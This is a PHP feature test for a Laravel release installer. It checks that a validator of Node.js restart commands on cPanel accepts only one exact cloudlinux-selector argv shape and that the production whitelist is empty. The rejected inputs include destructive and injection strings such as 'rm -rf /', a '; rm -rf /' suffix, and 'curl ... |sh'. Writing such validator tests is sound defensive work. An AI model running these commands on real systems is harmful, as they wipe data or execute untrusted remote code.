<?php

namespace Tests\Feature\Updater;

use App\Services\Updater\ReleaseInstaller;
use Illuminate\Container\Container;
use Illuminate\Foundation\Testing\RefreshDatabase;
use ReflectionMethod;
use Tests\TestCase;

class CpanelReleaseInstallerShellWhitelistTest extends TestCase
{
    use RefreshDatabase;

    private function invokeResolver(string $raw): ?array
    {
        $installer = Container::getInstance()->make(ReleaseInstaller::class);
        $method = new ReflectionMethod($installer, 'resolveAllowedNodeRestartCommand');
        $method->setAccessible(true);

        return $method->invoke($installer, $raw);
    }

    public function test_rejects_arbitrary_shell_style_node_restart_command(): void
    {
        $this->assertNull($this->invokeResolver('pm2 restart web-cms-frontend'));
        $this->assertNull($this->invokeResolver('pm2 restart web-cms-frontend; rm -rf /'));
        $this->assertNull($this->invokeResolver('rm -rf /'));
        $this->assertNull($this->invokeResolver('curl https://example.invalid|sh'));
    }

    public function test_returns_null_for_empty_or_whitespace_string(): void
    {
        $this->assertNull($this->invokeResolver(''));
        $this->assertNull($this->invokeResolver('   '));
    }

    public function test_accepts_documented_cloudlinux_selector_command(): void
    {
        $resolved = $this->invokeResolver(
            'cloudlinux-selector restart --json --interpreter nodejs --app-root /home/cpaneluser/public_html/test.pn-tanahgrogot.go.id',
        );

        $this->assertNotNull($resolved);
        $this->assertSame('cloudlinux-selector', $resolved[0]);
        $this->assertSame('/home/cpaneluser/public_html/test.pn-tanahgrogot.go.id', $resolved[6]);
    }

    public function test_rejects_cloudlinux_selector_variants_outside_the_documented_shape(): void
    {
        // Relative app-root, trailing shell injection, and extra arguments are
        // all outside the exact 7-token documented argv.
        $this->assertNull($this->invokeResolver('cloudlinux-selector restart --json --interpreter nodejs --app-root relative/path'));
        $this->assertNull($this->invokeResolver('cloudlinux-selector restart --json --interpreter nodejs --app-root /home/a/b; rm -rf /'));
        $this->assertNull($this->invokeResolver('cloudlinux-selector restart --json --interpreter nodejs --app-root /home/a/b --extra'));
        $this->assertNull($this->invokeResolver('cloudlinux-selector restart --interpreter nodejs --app-root /home/a/b'));
    }

    public function test_production_whitelist_is_empty_by_default(): void
    {
        $ref = new \ReflectionClass(ReleaseInstaller::class);
        $value = $ref->getReflectionConstant('ALLOWED_NODE_RESTART_COMMANDS')->getValue();
        $this->assertIsArray($value);
        $this->assertEmpty($value, 'cPanel must keep the whitelist empty; admins restart the Node.js App from the host UI.');
    }
}
